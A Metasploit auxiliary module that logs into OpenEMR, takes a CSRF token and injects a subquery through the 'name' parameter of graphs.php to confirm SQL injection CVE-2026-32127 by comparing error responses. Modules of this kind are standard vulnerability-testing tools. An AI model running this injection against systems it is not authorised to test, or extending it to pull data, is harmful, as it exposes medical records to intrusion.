##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Authenticated SQL Injection in graphs.php',
        'Description' => %q{
          Authenticated SQL injection (CWE-89) in library/ajax/graphs.php of OpenEMR
          prior to 8.0.0.1. The POST parameter 'name' is concatenated into the column-alias
          position of a SELECT via add_escape_custom(), which escapes quotes but not commas,
          parentheses or subqueries. When 'table' begins with 'LBF' the vulnerable LBF branch
          runs, letting an authenticated user with the patients/med ACL inject SQL through
          the alias. The endpoint is CSRF-gated (csrf_token_form). This module confirms the
          vulnerability via error-based differential detection using a non-existent table
          reference in a subquery.
        },
        'Author' => [
          'AMENDER / Rezwanul Haque', # Original PoC author
          'AMENDER'                    # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-32127']
        ],
        'DisclosureDate' => 'Mar 11, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [false, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default'])
      ]
    )
  end

  def run
    cookies = do_login
    return if cookies.nil?

    csrf_token = get_csrf_token(cookies)
    if csrf_token.nil?
      print_error('Failed to retrieve CSRF token')
      return
    end

    print_status("Retrieved CSRF token: #{csrf_token}")

    # Differential detection: benign vs injected payload
    benign_body = send_exploit_request(cookies, csrf_token, 'xx')
    if benign_body.nil?
      print_error('Benign request failed')
      return
    end

    marker = 'amndr_no_such_tbl_x7'
    injected_name = "xx, (SELECT 1 FROM #{marker}) zz"
    injected_body = send_exploit_request(cookies, csrf_token, injected_name)
    if injected_body.nil?
      print_error('Injected request failed')
      return
    end

    # Check for differential SQL error
    benign_has_error = benign_body.downcase.include?('sql statement failed') ||
                       benign_body.downcase.include?('query failed')
    injected_has_error = (injected_body.downcase.include?('sql statement failed') ||
                          injected_body.downcase.include?('query failed')) &&
                         injected_body.include?(marker)

    if injected_has_error && !benign_has_error
      print_good('CVE-2026-32127 CONFIRMED - alias-position SQL injection in graphs.php name parameter')
      idx = injected_body.downcase.index('sql statement failed')
      if idx
        evidence = injected_body[idx, 300]
        print_good("Injected marker reflected in SQL error: #{evidence}")
      end

      report_vuln(
        host: rhost,
        port: rport,
        name: name,
        refs: references,
        info: "SQL injection confirmed via error-based detection with marker: #{marker}"
      )
    else
      print_error('Not confirmed (no differential SQL error)')
      print_error("Benign response (first 160 chars): #{benign_body[0, 160]}")
      print_error("Injected response (first 160 chars): #{injected_body[0, 160]}")
    end
  end

  def do_login
    site = datastore['SITE']
    username = datastore['USERNAME']
    password = datastore['PASSWORD']

    # Phase 1: Seed the PHP session
    print_status('Seeding PHP session...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login_screen.php'),
      'vars_get' => { 'site' => site }
    )

    unless res
      print_error('No response from login screen - connection failed')
      return nil
    end

    cookies = res.get_cookies
    if cookies.to_s.empty?
      print_error('No session cookie received from login screen')
      return nil
    end

    print_status("Session seeded, cookies: #{cookies}")

    # Phase 2: POST login credentials
    print_status('Sending login credentials...')
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => username,
        'clearPass' => password,
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response from login POST')
      return nil
    end

    # Check for login failure indicators
    location = res.headers['Location'].to_s
    if location.include?('login_screen.php') || location.include?('error=1') ||
       res.body.to_s.include?('login_screen.php') || res.body.to_s.include?('error=1')
      print_error('Login failed - check credentials')
      return nil
    end

    # Refresh cookies if new ones were set
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    # Phase 3: Two-phase login - follow token_main redirect
    if location.include?('token_main')
      print_status('Following two-phase login redirect...')
      res = send_request_cgi(
        'method' => 'GET',
        'uri' => location,
        'cookie' => cookies
      )

      unless res
        print_error('No response from token_main redirect')
        return nil
      end

      new_cookies = res.get_cookies
      cookies = new_cookies unless new_cookies.to_s.empty?
    end

    print_good("Login successful as #{username}")
    cookies
  end

  def get_csrf_token(cookies)
    site = datastore['SITE']

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'finder', 'dynamic_finder.php'),
      'cookie' => cookies,
      'vars_get' => { 'site' => site }
    )

    unless res && res.code == 200
      print_error('Failed to fetch CSRF token source')
      return nil
    end

    body = res.body.to_s

    # Check for session issues
    if body.include?('Site ID is missing') || body.include?('login_screen.php')
      print_error('Session invalid or site ID missing when fetching CSRF token')
      return nil
    end

    # Try both attribute orders for csrf_token_form
    # Order 1: name before value
    match = body.match(/name=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/)
    return match[1] if match

    # Order 2: value before name
    match = body.match(/value=["']([^"']+)["'][^>]*name=["']csrf_token_form["']/)
    return match[1] if match

    # Try id-based match as fallback
    match = body.match(/id=["']csrf_token_form["'][^>]*value=["']([^"']+)["']/)
    return match[1] if match

    nil
  end

  def send_exploit_request(cookies, csrf_token, name_value)
    site = datastore['SITE']

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'library', 'ajax', 'graphs.php'),
      'cookie' => cookies,
      'vars_get' => { 'site' => site },
      'vars_post' => {
        'csrf_token_form' => csrf_token,
        'table' => 'LBFamndr',
        'name' => name_value,
        'title' => 't'
      }
    )

    unless res
      print_error('No response from exploit request')
      return nil
    end

    body = res.body.to_s

    # Check for session/CSRF issues
    if body.include?('Site ID is missing')
      print_error('Site ID is missing from session data')
      return nil
    end

    if body.include?('csrfNotVerified') || body.include?('authentication')
      print_error('CSRF token invalid or authentication issue')
      return nil
    end

    body
  end
end